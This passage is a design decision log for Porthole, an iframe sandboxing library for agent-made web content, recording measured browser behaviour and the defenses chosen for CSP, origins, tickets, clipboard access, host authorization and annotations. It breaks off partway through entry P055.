## P033 · 2026-10-11 · The embedding page frames nothing by default: `frame-src 'none'` for opaque content · Accepted

**Decision.** `embedderCsp` no longer includes `'self'`: for opaque displays it is
`frame-src 'none'; child-src 'none'`; served and external displays add their content
origins, and a host its own frames through `embedder.frameSrc`, where `'self'` is
accepted only by name. Resolves DESIGN's open question on `'self'`.
**Why.** Measured on Chromium and WebKit: a `srcdoc` frame loads and runs under its
embedding page's `frame-src 'none'`, so `'self'` bought opaque content nothing but a way
to navigate its frame to the host's own origin, a request carrying whatever the content
puts in its URL, with any of the host's `SameSite=None` cookies. Probe `5.host-origin`
asserts no such request; the `embedder-self` control makes it fail. This tightens a
default (PRINCIPLE 1 allows that freely); a host that frames its own pages names `'self'`
and accepts that navigation.
**Rejected.** Keeping `'self'` (the first host's policy) for compatibility.
**Revisit when** an engine stops letting `srcdoc` frames load under `frame-src 'none'`
(the opaque-origin probes would fail at once).

## P034 · 2026-10-11 · The React binding owns lifecycle and page state; the core owns everything else · Accepted

**Decision.** `@botiverse/porthole/react` is mounting and lifecycle only: a
`PortholeProvider` per page holds the live-frame registry (`admitFrame`, the first host's
policy: frames off screen longest stop first, a stopped one keeps its height and offers
"Run again"), the heights displays reported (by display id), and the default dialog
queue; a `PortholeFrame` per display mounts the core's `createHost` when it nears the
screen, feeds it `content`/`partial`/`scheme` (and its id and title), and makes a new
display only for a new `config`, `document` or `instance` (or `generation`). It is
written in TSX (the React lint rules only understand JSX; a host's bundler or the
package's build compiles it). Handlers are read
from the latest props. The cap is each config's `limits.maxLiveFrames`. Without a
provider, frames run against a page-wide registry and no one confirms (gated calls are
refused). The shell reports no size before it has drawn something.
**Why.** These are the first host's widget-frame behaviors (OBJECTIVE 4: its code
reduced to config plus callbacks), and they are page state a framework binding owns,
not isolation. Measured while testing: the first host's shell reported an empty
shell's height at its handshake, which overwrote a display's remembered height and
made a re-mounted frame jump; `11.size` now asserts the first size is the content's.
**Rejected.** A binding with its own frame or protocol code; a default with no
provider that silently auto-confirms.
**Revisit when** a second framework needs a binding (then move the registry and
heights into a framework-free module both use: `live.ts` already is).

## P035 · 2026-10-11 · Firefox joins the gate; its differences are measured and need no new wall · Accepted

**Decision.** Completes P017: every Playwright suite (leak, served, MCP examples, React)
runs on Chromium, WebKit and Firefox, and every negative control was run on Firefox.
All leak probes passed on Firefox as they stood; no defense was added for it. Its
differences, each measured (Firefox 155, Playwright 1.63):
- A navigation the embedding page's `frame-src` blocks **keeps** the frame's document
  (Chromium and WebKit replace it with an error page, so their displays restart, P031).
  The React binding's recovery test therefore navigates to `about:blank`, which every
  engine follows.
- A frame without `allow-popups` gets an exception from `window.open` (the others get
  `null`): no window either way. The served `no-popups` cases accept both.
- Firefox sends no STUN to a loopback server by default, which left `3.webrtc` without
  its positive control; the suite's Firefox project sets
  `media.peerconnection.ice.loopback` (test environment only), and an unsandboxed peer
  connection then reaches the oracle while the sandboxed one, without constructors, can't.
- Without the embedding CSP, Firefox still refuses a frame's own navigation to `data:`
  (`5.data` holds under the `embedder-csp` control); the other navigations out fail, as
  on the other engines.
- Like Chromium, Firefox opened no preconnect even unsandboxed (`sync-guard` alone fails
  nothing on it); WebKit stays the weakest engine there (P030).
- A click in the frame reaches the host page's user activation; a new child frame's
  realm is unreachable in the task that made it (a `TypeError`, not a `SecurityError`).
- Headless Firefox has no WebGL on a machine without a GPU (Mesa installed or not): the
  threejs example cases skip there with that reason; they are about the machine, not
  Porthole. A Playwright worker crashed once (SIGSEGV) and never again on rerun.
- Waiting on script in a frame that `frame-ancestors` refused never settles on Firefox;
  the served `frame-ancestors` case bounds that wait.
**Why.** PRINCIPLE 6: engines differ, so each is measured and the weakest decides. Firefox
is weaker nowhere the suite can see.
**Revisit when** an engine version changes any of these (the probes and controls will say
which), or Firefox gains a synchronous hint path like WebKit's.

## P036 · 2026-10-11 · A host's origin may have any scheme, still exact · Accepted

**Decision.** The origins the shell takes messages from, and `/server`'s `hostOrigins`, are
exact origins of any scheme (`scheme://host[:port]`, lowercase, no path): a desktop app's own
registered scheme (`ferry://app`, `app://local`, `tauri://localhost`) works like `https://`.
`"null"` is refused with a message saying why (an opaque origin isn't one origin; `file:` pages
and unregistered custom schemes have one), as are wildcards, paths and uppercase. A custom-scheme
host is never the same site as web content, so the same-site check doesn't apply to it. Errors on
origins say what to do: http and ws are allowed on loopback names only ("use https"), and a
same-site content origin is refused with the host and the rule named. Item 0 (and 10) of 0.1.1.
**Why.** The first host's packaged desktop app serves its UI from `ferry://app`, and nothing
mounted there; the checks were written for the web. The check that matters (the sender is the
frame's parent, from exactly this origin) is unchanged.
**Rejected.** Accepting `"null"` (any opaque page would pass the origin check).
**Revisit when** a host must run from an opaque origin (then it needs another channel to prove
it is the parent).

## P037 · 2026-10-11 · A url-mode frame may opt into popups, modals and downloads · Accepted

**Decision.** `presets.url({ sandbox: [...] })` adds tokens from a documented set
(`URL_SANDBOX_EXTRAS`: `allow-popups`, `allow-popups-to-escape-sandbox`, `allow-modals`,
`allow-downloads`) to url mode's baseline (`allow-scripts allow-same-origin allow-forms`). Nothing
else, never `allow-top-navigation*` (refused by name), and only in url mode. The safe default
stays: no extras. Item 7 of 0.1.1.
**Threat it re-opens.** The framed app (the person's own running app, on its own origin) may
open windows (which, with `-to-escape-sandbox`, are unsandboxed top-level pages of its origin),
show modal dialogs over the host, and start downloads. Bounded by: its origin is a separate site
from the host's (`checkFrameLocation`, P020), so a window it opens can't reach the host; it still
can't navigate the host's page; it is the host's policy to opt in (PRINCIPLE 8), for an app the
person runs. The React url-mode test shows the default refuses a popup and top navigation, and
the opt-in allows the popup and still refuses top navigation, on all three engines.
**Rejected.** A free-form token list; extras for agent-made content (inline, artifact, views).
**Revisit when** a host needs another token (add it to the set, with its test).

## P038 · 2026-10-11 · The embedding page's CSP restricts frames only (no child-src) · Accepted

**Decision.** `embedderCsp` is `frame-src …` alone; it no longer repeats the sources in
`child-src`. Item 4 of 0.1.1.
**Why.** Measured on Chromium, WebKit and Firefox: under 0.1.0's `child-src 'none'` the host's
own workers (blob and file) were blocked, since `worker-src` falls back to `child-src`. All three
engines read frames from `frame-src` (the item-5 probes pass without `child-src`), so the repeat
protected nothing and broke hosts. With no `child-src` (and no `default-src`), Porthole's policy
says nothing about workers at all, whatever the host's own policy says.
**Rejected.** Emitting `worker-src 'self' blob:` (it would restrict hosts that load workers from
elsewhere).
**Revisit when** an engine Porthole supports reads frames only from `child-src`.

## P039 · 2026-10-11 · A whole document takes the person's scheme only when it declares it · Accepted

**Decision.** An artifact page (or any whole document the shell renders) shows as its author
styled it, in light, unless it declares it supports both schemes
(`<meta name="color-scheme" content="light dark">`); then it takes the person's scheme
(`color-scheme`, `data-theme`) like a widget does. The theme variables are set either way (they
change nothing a page doesn't use). A host may set `theme.documents: "always"`. The manual says
so for artifact pages. Fragments (widgets) are unchanged. Item 12 of 0.1.1.
**Why.** A shown HTML file is the author's own page: forcing a dark `color-scheme` on a page
written for light turns its default text and canvas dark under its own light colors, and the
first host had to force light. The `11.document-theme` probe and its `document-theme` control
show both cases on every engine.
**Rejected.** Theming every document; never theming documents (pages that support dark should
follow the person).
**Revisit when** a host needs per-page control beyond the meta tag.

## P040 · 2026-10-11 · A display reports how its first document went · Accepted

**Decision.** Every display emits `outcome` once per run: `loaded`, `blocked` (with a reason:
`framing`, `cookies`, `session`, `upstream`, `not-found`, `error`, and the HTTP status where
there is one), or `timeout` (`limits.loadTimeoutMs`, 15 s by default). A shell or view is loaded
when its handshake completes. A url-mode frame, which has no handshake, is ready (`initialized`)
on its first load and fills its container (at least `minHeightPx`), since an app reports no size.
Pages of Porthole's `/server` tell their host how it went with an own-prefixed notification,
`porthole/notifications/frame-status`, posted to the host origins only: every status page says
`blocked` and why; a framed url-mode app is entered through a small page (not a redirect) that
says `entering`, checks the session cookie its own answer set was kept (`/__porthole/session`),
then goes on to the app, or says `blocked: cookies`. `issue` marks its locations `reports: true`,
so a load from which nothing spoke is a page that never ran (`blocked: framing`). A host's own
gateway may send the same notification. Items 1 and 13 of 0.1.1.
**Why.** A host needs to show its own fallback ("Open in a new tab") without pages of its own,
and a cross-origin frame can't be looked into: the only honest signals are the frame's loads,
its words, and time. Measured on all three engines (`leak/served/outcome.spec.ts`): a framed app
loads on Chromium and Firefox and is `blocked: cookies` on WebKit (P025); a host the server
doesn't allow gets `blocked: framing`; a used ticket `blocked: session`; a hanging load a
timeout; a served shell `loaded`, and `blocked: framing` from a foreign host.
**Limits.** Without `reports`, a frame the browser refused (its own policy, or the embedding
page's) still fires `load`, so it reads as loaded: only Porthole's pages (or a gateway that
speaks the notification) can say otherwise. An app's own `frame-ancestors` after entry likewise.
**Rejected.** Injecting a script into an app's pages (rewrites someone else's HTML, breaks under
its CSP); guessing from timing.
**Revisit when** browsers expose why a cross-origin frame failed, or MCP Apps defines a status
message (then speak it).

## P041 · 2026-10-11 · Porthole declares no test-only dependency; hosts register the conformance tests · Accepted

**Decision.** The package declares no dependencies, and React only as an optional peer.
`@playwright/test` and `@modelcontextprotocol/ext-apps` are no longer peers (optional or not):
`/conformance` runs on the host's own Playwright (and, for the App SDK probes, its own SDK,
skipped if absent). The tests are exported as entries (`leakTests`, `servedTests`) that a host
registers with its own `test()` in its own spec file, so they are located there and filtered by
that file or a probe id (`--grep "\[1\.connect\]"`); `defineLeakSuite`/`defineServedSuite`
remain for hosts that don't filter. Items 5 and 6 of 0.1.1.
**Why.** Some installs added the optional peers anyway (the first host's server image got
Playwright). A conformance runner is a host's test tool, not part of what it ships; and tests
registered inside the library were located in `node_modules`, so a host couldn't select them.
`test/package.test.ts` and `test/conformance-listing.test.ts` keep both true.
**Rejected.** A separate `@botiverse/porthole-conformance` package (a second package to publish
and version in lockstep, for one import); a CLI wrapper (the host's Playwright config already
runs its spec).
**Revisit when** a host's install layout can't resolve its own Playwright from the package (no
hoisting, Plug'n'Play): then split the package.

## P042 · 2026-10-11 · Confirm says accepted, declined or redirected, and may run the effect in its click · Accepted

**Decision.** A host's `confirm(request, proceed)` resolves `true`/`"accepted"`,
`false`/`"declined"`, or `"redirected"` (the person took it elsewhere, "Edit first": not sent,
refusal `redirected`, neither counted nor resetting). Only declines **in a row** mute a display;
an accepted call resets the count. `proceed()` runs the call's effect at once, inside the
caller's own gesture, and counts as accepted; the default dialog's yes calls it in its click, so a
handler that opens a window does so within the person's click. Items 8 and 11 of 0.1.1.
**Why.** The first host's "Edit first" counted as a decline and three of any declines muted a
widget, against its own original rule. An effect that needs a gesture (a window) can't wait for
a promise to settle on engines that end the gesture on the next task. Measured in Playwright on
all three engines: a yes given 1.5 s later, without `proceed`, still opened a window there, so
the tests show `proceed` works rather than that it is needed; real browsers' popup blockers are
stricter than headless ones.
**Rejected.** Running the effect in the dialog itself (the effect is the host's).
**Revisit when** a host needs more answers than these three.

## P043 · 2026-10-11 · Theme reads wait for the host's restyle; heights follow a renamed display; defaults can be dropped · Accepted

**Decision.** `setTheme` reads the host's values two animation frames after the flip (a host
that restyles its page on its next frame has by then); `refreshTheme()` (React: a new `themeKey`)
reads them again without a flip. A display renamed while it runs keeps its remembered height
under its new id, and `PortholeFrame`'s `aliases` find it under ids it had for a frame that
mounts anew. A host drops default theme variables with `null` in a preset's theme. Items 2, 3
and 9 of 0.1.1.
**Why.** The first host's design system swaps tokens a frame after its scheme flips, so a frame
read stale colors; its streamed widgets changed id and jumped when they mounted again; its
palette needs none of Porthole's chart colors. Each has a React test in a real browser (an async
restyle, a rename then a remount, an alias) and the agreement test covers a theme without the
chart colors and the accent.
**Rejected.** A fixed delay in milliseconds (frames are what a restyle waits on).
**Revisit when** a host restyles later than its next frame without being able to signal it.

## P044 · 2026-10-11 · `/server` runs on any web-standard runtime: its hashing is plain JavaScript · Accepted

**Decision.** `/server` loads no Node module. SHA-256 and HMAC-SHA-256 are plain JavaScript
(`src/server/crypto.ts`, FIPS 180-4 and RFC 2104), randomness comes from
`crypto.getRandomValues`, and base64url and the constant-time compare are its own. It runs on
Cloudflare Workers without `nodejs_compat`, and on Node, Deno and Bun. Its outputs are byte for
byte those of 0.1.1's `node:crypto`, so labels, tickets and cookies issued before still hold.
Item 1 of 0.1.2.
**Why.** Web Crypto's HMAC is asynchronous, and `originFor` is synchronous (a host computes an
origin while it renders): async hashing would have changed the API. The inputs are a few dozen
bytes (a scope, a ticket, a cookie), so speed doesn't matter. `nodejs_compat` is a flag a host
may not want, and it pulls in polyfills. Tested three ways:
- the standard vectors (NIST, RFC 4231) and agreement with `node:crypto` (`test/crypto.test.ts`);
- a static check that nothing `/server` loads imports a `node:` module or uses `Buffer`,
  `process` or `require`;
- a Worker bundled from `/server`, run in workerd (Miniflare) with no compatibility flags and a
  real D1 database (`test/workers.test.ts`).

The Worker test covers the flat names, a ticket once, the cookie on a reload, a race, an
anonymous link, a revocation, and the reserved namespaces.
**Rejected.** `nodejs_compat` (the host's flag to set, not ours to require); Web Crypto (async);
a hashing dependency (P041: none).
**Revisit when** Web Crypto has a synchronous HMAC, or a profile shows the hashing costs.

## P045 · 2026-10-11 · On Workers, tickets live in D1, taken by one `DELETE … RETURNING`; never in KV · Accepted

**Decision.** `d1TicketStore(db)` keeps tickets in a D1 table (`d1TicketSchema()`, applied once as
a migration). A ticket is taken by a single statement, `DELETE … WHERE id = ? RETURNING`, so two
requests racing for one ticket can't both get it. Expired tickets are swept as new ones go in.
The rows hold the ticket's hash only, as in memory. Sessions stay signed cookies with no store;
the host revokes them through its per-request check (P050). The in-memory store remains the
default. Item 2 of 0.1.2.
**Why.** A ticket must open its content once, across every isolate of a Worker. D1 runs writes
on its single primary, one statement at a time. Workers KV is eventually consistent (a write or a
delete may take up to a minute to be seen elsewhere) and has no atomic read-and-delete, so a
ticket read in two places could be used twice. Measured on real D1 in workerd: two requests
racing for a ticket get one 200 and one 401. Unit tests run the same SQL on SQLite (expiry, the
sweep, table names).
**Rejected.** KV (above). A Durable Object store would be just as strict, but each host would
need a class binding and its migrations; the host this was built for already has D1. A session
store (a cookie is enough; revocation is the host's check).
**Revisit when** a host uses D1 read replicas through the Sessions API. A `DELETE` is a write and
goes to the primary, but a store that read first would not be safe.

## P046 · 2026-10-11 · Anonymous grants for public links · Accepted

**Decision.** `issue(instance, { anonymous: true, subject? })` mints a ticket that names no
viewer, for public links. Only documents qualify (a shell, an artifact version, the MCP Apps
sandbox proxy), never a url-mode app. Every other rule is the same as for a named viewer:
- the ticket works once, for a short time, and is bound to one instance (for an artifact, one
  version);
- the cookie it buys is `__Host-`, `HttpOnly`, of that origin and that instance only;
- only the host origins may frame the content.

The host's check sees `anonymous: true` and an empty viewer. A grant naming both a viewer and
`anonymous` is refused. Item 3 of 0.1.2.
**Risk it re-opens.** Whoever reaches the host's public route gets the content. That route is
the only gate, because Porthole can't tell a link's holder from anyone else. A cookie bought
anonymously keeps opening that instance until its `sessionSeconds` end. Unsharing takes effect
at once only if the host's check looks at the share: give the grant the share id as its
`subject`, and deny it once unshared (P050). Anyone can make the public route mint tickets, so
the host rate-limits it (tickets expire and are swept).
**Bounded by** the server tests (once per ticket, never another instance, never an app, a viewer
and `anonymous` together refused) and the Worker test.
**Rejected.**
- A long-lived public URL without a ticket: a reusable bearer URL that shows up in logs and
  referrers and never expires.
- Public content without a cookie: a reload would show nothing.
- Anonymous url-mode apps: every request to someone's running app, with its data and sessions,
  would be open.

**Revisit when** a host needs anonymous access to an app (then a decision of its own).

## P047 · 2026-10-11 · A host may name content origins itself; other servers' namespaces are reserved · Accepted

**Decision.** `content.name(scope)` gives the label a scope is served on, and Porthole checks the
answer:
- it is one lowercase DNS label (`a-z0-9-`, at most 63, no hyphen at either end);
- it is not in an IDNA form (`xn--`, any `??--`);
- it is not `reserved`.

`prefixedName("a-")` is the one-to-one naming most hosts want (`a-<scope>`, scopes already
label-safe, anything else throws rather than fold into another scope's name). `content.reserved`
lists labels that belong to other servers under the same domain: `f`, for a server whose domain
is `f.<domain>` and whose origins are `<label>.f.<domain>`, or `www`. This server never names
them, and a request for one, or for anything under one, gets null and goes to the host's routes.
Any other deeper name still gets this server's 404. The keyed label (24 base32 characters) stays
the default. A keyed label never has a hyphen and a prefixed one always does, so the two
namespaces never meet. Item 4 of 0.1.2.
**Why.** A host with ids of its own wants stable, readable origins (`a-<id>.example-usercontent.com`)
next to another host's under the same content domain (`<instance>.f.example-usercontent.com`).
**Risks.**
- A host's names are guessable. Nothing opens without a ticket or a cookie, but the keyed
  default also hides which scopes exist.
- A naming that maps two scopes to one label merges their origins (storage, cookies). The helper
  is one-to-one; a host's own function must be too.
- Every label under one registrable domain is same-site with every other. `__Host-` cookies
  can't be set across labels, but SameSite doesn't separate them. Put the content domain on the
  Public Suffix List, and each nested namespace with it (`example-usercontent.com` and
  `f.example-usercontent.com`), so each origin is a site of its own.

**Rejected.** Free-form names (dots would nest namespaces, uppercase and IDNA forms would make
names that read as something else); a registry of names in Porthole (the host's ids are the
host's).
**Revisit when** the Public Suffix List entry lands: then the same-site note above can go.

## P048 · 2026-10-11 · Artifact pages reach library CDNs only by the host's config · Accepted

**Decision.** For artifact pages to load libraries, a host passes `egress: LIBRARY_CDNS` to
`presets.artifact`. For served pages it does so under a config name of its own that the
instance's `document.preset` selects (the harness's `artifactCdn`). Nothing else changes. The
default artifact preset stays closed (P022). Item 5 of 0.1.2.
**Why.** Agent-made pages often load a chart or diagram library. Opening the CDNs is a fair
choice for a host to make, but it is the host's (P022). Tested on all three engines, both opaque
and served in domain mode (`leak/cdn.spec.ts`):
- a page's `<script src>` from a listed CDN loads;
- one from any other origin doesn't reach the network;
- under the default preset, nothing does.

The CDN is routed inside the test, so nothing leaves the machine, and a request reaches the
route only if the frame's CSP let it out.
**Risk (the host's, as P022 says).** Code from the CDNs is code the host doesn't control (a
compromised or typo-squatted package runs in the frame). It still runs inside the sandbox and
egress, but a path requested from an open CDN is a narrow write channel whose reader is the CDN's
operator. The manual teaches pinning versions.
**Revisit when** hosts want subresource integrity required on CDN scripts (the manual could
demand it, and the shell could check it).

## P049 · 2026-10-11 · A url-mode frame may be delegated clipboard writes and full screen · Accepted

**Decision.** `presets.url({ permissions: ["clipboard-write", "fullscreen"] })` (config
`permissions`, url mode only, from `URL_PERMISSIONS`) sets the frame's `allow` attribute. By
default it delegates nothing (`allow=""`), and the other modes always delegate nothing. Item 6 of
0.1.2 (the first host's backlog).
**Risk it re-opens.**
- Clipboard writes: the app can put any text on the clipboard in a click (pastejacking: a
  command that looks like one thing and is another).
- Full screen: the app can cover the whole screen and draw a fake host or OS. The browser shows
  its own notice, and Esc leaves.

Both need the person's click. A url-mode app is a running app the host chose to show, on an
origin of its own.
**Measured** (`leak/served/permissions.spec.ts`, with the clipboard permission granted, so the
delegation alone stands in the way):
- Full screen follows the delegation on Chromium, WebKit and Firefox (`fullscreenEnabled`, and
  `requestFullscreen` in a click).
- Clipboard writes follow it only on Chromium. WebKit and Firefox let any frame write the
  clipboard in a click, delegated or not, so there default-off is no wall.

Negative control: `url-permissions` (delegate both by default) fails the default case on all
three engines.
**Rejected.** `clipboard-read` (reads what the person copied anywhere); camera, microphone,
location and the rest (a decision each, if ever); delegation in opaque or domain mode
(agent-written HTML).
**Revisit when** WebKit or Firefox enforce the clipboard-write policy feature (then the
measurement changes), or a host needs another feature.

## P050 · 2026-10-11 · The host's check runs on every request; Porthole carries the host's decision and never makes it · Accepted; amended by P089

**Decision.** `ServerOptions.authorize = { check(request), ttlSeconds? }`. Porthole calls it after
a ticket or cookie verifies and before anything of the content is served: a document's first
load and its reloads, a url-mode app's entry and its every request, `/__porthole/session`, and
`access()` (a host's WebSocket path).
- **Input.** The scope, the instance, the viewer (or `anonymous`), the request, and the host's
  own opaque `subject`. The host sets the subject at `issue` (512 characters at most); it is
  signed into the ticket and the cookie and never interpreted.
- **Answer.** `{ allow: true }` or `{ allow: false, code? }`. A deny, or a check that throws, is
  a 403 status page with reason `denied` and the host's code (`[a-z0-9-]{1,40}`, dropped
  otherwise). The page tells the display, whose `outcome` is `blocked: denied` with the code,
  even after `loaded`.
- **Caching.** None by default. `ttlSeconds` (at most 300) reuses an answer for the same
  instance, viewer, subject and session.

The scope line, now in PRINCIPLE 8 and ARCHITECTURE: authentication and authorization *policy*
are the host's; carrying the host's decision safely onto the content domain is Porthole's
*mechanism*. Item 7 of 0.1.2.
**Why.** A session cookie good for an hour outlived a revoked share or a member who left.
Sessions are stateless (P045), so revocation needed either a session store in Porthole (and with
it a notion of who someone is) or the host's own check. The check lets the host apply its own
policy (shares, membership, deletion) while Porthole knows nobody.
**Measured** on all three engines (`leak/served/authorize.spec.ts`):
- A framed url-mode app mid-session: its very next request is a 403, its reload shows the denied
  page, and the host gets `[loaded, blocked: denied (revoked)]`. This runs on Chromium and
  Firefox; WebKit keeps no cookie in a cross-site frame (P025), so a framed app never has a
  session there.
- A framed page's next load (WebKit: `session`, for the same reason).
- A revoked subject's ticket, framed: denied on all three.
- In a tab of its own, an app's next request and a page's reload: denied on all three.

Negative control: `authorize` (the harness's server without the check) fails every case except
WebKit's framed page, which expects `session` either way.
**Limits.**
- What is already loaded keeps running until its next request. An app's own fetches get a 403
  the app must handle; the host hears of it at the next load.
- A `ttlSeconds` delays revocation by up to that long.
- The check's latency is on every request (a host caches its own lookups, or sets a short TTL).

Found on the way: the url-mode entry page could leave for the app before its own load, and then
the host never counted that load and never decided `loaded`. It happened reliably in the full
suite on Chromium under load. The entry page now leaves only once it has loaded.

**Rejected.** Identity, sessions or revocation lists inside Porthole (PRINCIPLE 8); short
sessions as revocation (still a window, and more tickets).
**Revisit when** a host needs Porthole to push a revocation into a loaded frame (it can't today:
a cross-origin frame is the content's).

## P051 · 2026-10-11 · Content never writes the clipboard · Accepted

**Decision.** Content cannot write to the clipboard by itself, on any engine. The first host's
owner decided this.

The walls are:
- The frame's `allow` denies `clipboard-read` and `clipboard-write` by name.
- The shell makes the async Clipboard API refuse (`write`, `writeText`, `read`, `readText`).
- `execCommand` refuses `copy`, `cut` and `paste`.
- Copy and cut events are stopped at the window before any listener of the content's runs. A
  copy the person makes still copies their selection as the browser makes it.

Copy buttons go through the host instead (P052). Url mode is unchanged: an app is someone's own
running app, and only the host can delegate clipboard writes to it (P049). Item 1 of 0.1.3.

**Why.** Measured on 0.1.2: a click in an opaque widget wrote the clipboard on all three engines.
- WebKit and Firefox allowed the async API.
- All three allowed the copy command and copy listeners that swap what the person copied.

Pastejacking into a terminal is a real risk for coding-agent hosts. A "copy this command" button
that copies something else needs only a click.

**Measured** (`13.clipboard-api`, `13.clipboard-command`, `13.clipboard-event`; the oracle is the
person's own clipboard, written and pasted on the host's page): every wall holds on Chromium,
WebKit and Firefox. The negative control `clipboard` takes out the shell's walls:
- The async API then writes on WebKit and Firefox. Chromium still refuses it through the `allow`
  denial.
- The copy command and copy listeners then write on all three.

Moving the person's selection on their copy keystroke changed nothing on any engine, so no wall
is claimed for it.

**What stays open.** Text hidden by CSS inside what the person selects goes with their copy. That
copy is the browser's own, which the shell doesn't rewrite. Hosts point people at copy buttons,
whose toast shows exactly what was copied.

**Rejected.**
- A per-widget opt-in for direct writes: any widget would opt in.
- Rewriting the person's own copy to "visible text only": an arms race with CSS, and it breaks
  honest copies.

**Revisit when** browsers let a page veto a cross-origin frame's clipboard writes (then the shell
wall is a second one), or the person's copy can be shown before it lands.

## P052 · 2026-10-11 · Copy buttons call `copyText`: the host copies, and shows what · Accepted

**Decision.** A new capability, `copyText({ text })`:
- **Gates:** a click (`user-activation`, which the shell and the host check), and 30 a minute.
- **Limit:** at most `MAX_COPY_CHARS` (20,000) characters.
- **Served by the host:** its handler writes the clipboard on the host's own page (the core's
  `writeClipboard` helper tries the async API, then the copy command) and shows the person what
  was copied.
- **Reached by:** the shell global `copyText(text)` in inline widgets and artifact pages, or
  Porthole's own request `porthole/copy-text` (MCP Apps has no clipboard request).

The React binding serves it by default. The provider's handler writes the clipboard and shows a
small toast (`CopyToast`) with the text, clipped to four lines and 280 characters, plus its length
when clipped. If the write failed, the toast says so and offers a Copy button: a click on the
host's own page, which writes it. A host's own `copyText` handler replaces it.

The manual tells authors to use `copyText` for every copy button; the widget topic says the
clipboard is closed to them otherwise. Item 1 of 0.1.3.

**Why.**
- Copy buttons are common in agent-made content.
- The host's page can write the clipboard in the person's click, because a click in a frame gives
  its ancestors user activation (measured on all three engines in 0.1.2, and the copy itself in
  0.1.3).
- Showing the text lets the person see what they are about to paste.
- No confirmation dialog: a copy has no effect until the person pastes, and the toast shows it
  then.

**Measured:**
- `12.copy-text`: a call on load is refused, and the whole text reaches the handler from a click.
- `leak/react.spec.ts`: the toast shows the clipped text, the person's clipboard holds the whole
  text, and a failed write is recovered by the toast's own button. All on three engines.

**Rejected.** A confirm gate by default (too heavy for a copy; a host can add one, and its dialog
shows the text); writing from inside the frame (P051).
**Revisit when** MCP Apps defines a clipboard request (then the adapter maps it).

## P053 · 2026-10-11 · Annotations are mechanism: the host's comments, anchored in content it can't trust · Accepted; amended by P104, P105

**Decision.** A new optional capability, `annotate`, declared by the host. It is for inline widgets
and artifact pages, and for MCP Apps views where the host chooses. With it, the host can:
- let a person pick an element or select text to comment on;
- mark existing anchors over the content;
- bring one into view;
- learn where each anchor is now, or that it is orphaned.

Policy (who may comment, where comments are stored, what they look like next to the frame) stays
the host's (PRINCIPLE 8). The runtime is spliced into the shell only where `annotate` is declared.

**Messages.** Porthole's own (P002):
- Host to frame: `porthole/annotate.start | stop | show | focus | clear`.
- Frame to host: `selected` (an anchor plus a rect in the frame's viewport), `unselected`,
  `cancelled` and `anchored`.

**Anchors.** W3C Web Annotation selectors, so an anchor can be found again after the content
changes: `CssSelector`, `TextQuoteSelector` (with prefix and suffix) and `TextPositionSelector`,
at most one of each. Finding one again is best-effort, with an explicit `orphaned`.

**Item.** 2 of 0.1.3. The host this matches (an artifact viewer with its own injected bridge) can
drop its bridge. Its features are covered:
- element grab with a hover outline and a name tag;
- selection to comment, with a host-drawn affordance at the reported rect;
- jump with a flash;
- live updates.

It also gains persistent marks and re-anchoring across versions, which it lacked.

**Trust.** The shell shares the content's realm, so content can interfere or fake any report. The
host therefore:
- takes a selection only while it asked for that kind, a cancel only while picking, and results
  only for its own marks;
- rebuilds every report from known fields within `ANNOTATION_LIMITS` and drops the rest;
- rate-limits reports at 120 a minute through the bridge.

What a frame reports is a UI hint, never a permission. It decides where a comment is drawn,
never who may see or do anything.

A pick's click never reaches the content's own handlers only while the content patches none of
the built-ins the shell calls then (P105): content that replaces `Event.prototype`'s
`stopImmediatePropagation` hears it. Nothing it learns so is more than what it could tell anyway
(that the person clicked, and where).

**Measured** (`leak/annotate.spec.ts`, on Chromium, WebKit and Firefox):
- picking, cancelling, selecting, and both together;
- marks, focus and clear;
- re-anchoring on a revised page (by id, by moved words, by respaced words, and a deleted one
  orphaned);
- live changes reported only when they change;
- an MCP Apps view;
- a hostile page faking every kind of report. The negative control `annotation-checks` fails it.

**Rejected.**
- Wrapping anchors in `<mark>` elements: it rewrites the content's DOM and breaks its scripts and
  styles.
- The CSS Custom Highlight API alone: it can't outline elements and isn't in every engine
  Porthole supports.
- XPath selectors: brittle to the edits agents make.

**Revisit when** content needs to cooperate (an author-declared anchor id API), or MCP Apps defines
annotations.

## P054 · 2026-10-11 · On a page with a nonce-based script-src, the shell carries the host's nonce · Accepted

**Decision.** A host whose page sends a nonce-based `script-src` (no `'unsafe-inline'`) passes its
nonce to Porthole: `HostOptions.nonce` (a string, or a function read each time a frame starts),
or `PortholeProvider`'s `nonce`. An opaque frame's shell document then carries it on its
`<script>` and `<style>`. The shell gives it to every script it runs for the content, and to the
annotation layer's style. Item 5 of 0.1.4 (the second host's friction).

**Why.** A `srcdoc` frame inherits the embedding page's whole policy, so a strict page blocked the
shell. The host this was built for had to run the conformance suite on a stripped page. Served
frames are navigations to an origin of their own, so they inherit nothing and need no nonce.

**Measured.** The whole leak suite runs again on a reference page whose policy is
`script-src 'nonce-…'; object-src 'none'; base-uri 'none'` (`leak/strict-csp.spec.ts`). It
passes on Chromium, WebKit and Firefox. Its negative control `nonce` (the shell without the
nonce) fails it.

**Risk.** The frame learns the page's nonce:
- its scripts carry it;
- the shell's own script element is in its document.

A nonce is per response. It helps an attacker only together with a markup injection into that
same response of the host's page, which the content can't make by itself. A host that also
renders content-supplied HTML in its own page has a bigger problem than the nonce.

**Limits.** Inline event handlers in content (`onclick="…"`) stay blocked by such a policy, as they
are on the page itself; scripts and `addEventListener` work. A nonce-based `style-src` would also
block the content's inline styles; the shell doesn't rewrite those.

**Rejected.**
- Hash-based sources Porthole publishes for its shell: the content's scripts would still be
  blocked.
- `data:` or `blob:` frames to escape inheritance: they inherit too, or need `frame-src` entries.
- Requiring `'strict-dynamic'`: it's the host's policy to choose.

**Revisit when** browsers let an embedding page give a `srcdoc` frame a policy of its own instead
of its own.

## P055 · 2026-10-11 · What the content did wrong and what failed on the host's side are separate · Accepted

**Decision.** A display reports `contentError` (what the content threw, what the sandbox blocked,
that it kept navigating its frame away: the agent's to hear and fix) apart from `hostError`
(`{ message, kind }`). `kind` is `locate` when the host's locator rejected; in the React binding
it can also be `mount` (a display that couldn't be made) or `annotations` (an annotation call
refused). A failed locate also ends the display's load as `outcome: blocked, reason: locate`.

`error` still fires for both, now with `source: "content" | "host"`, so hosts that listened there
keep working. The React binding adds `onContentError` and `onHostError`; `onError` now gets
`(message, source)`. Item 1 of 0.1.4 (both hosts' friction).

**Why.** Both hosts forward the content's errors to the agent. A failed locate (the server down,
access gone) is the host's own, and the agent would have tried to fix a widget for it. One host
tagged its own messages to tell them apart; the other caught inside its locator. A failed locate
also used to leave no outcome at all.

**Tested.** On all three engines:
